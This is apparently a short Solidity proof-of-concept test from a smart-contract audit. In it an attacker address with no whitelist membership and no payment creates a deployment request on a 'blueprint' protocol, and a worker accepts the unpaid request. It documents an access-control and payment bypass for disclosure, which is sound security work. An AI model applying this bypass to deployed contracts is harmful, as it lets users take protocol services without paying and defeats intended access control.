// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(address(0xB0B));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("attacker-project-l08");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        // Attacker has no whitelist membership and pays nothing.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
        assertTrue(requestID != bytes32(0), "no request created");

        // A worker accepts the unpaid request.
        address worker = address(0xBEEF);
        vm.prank(worker);
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "worker did not accept unpaid request");
    }
}
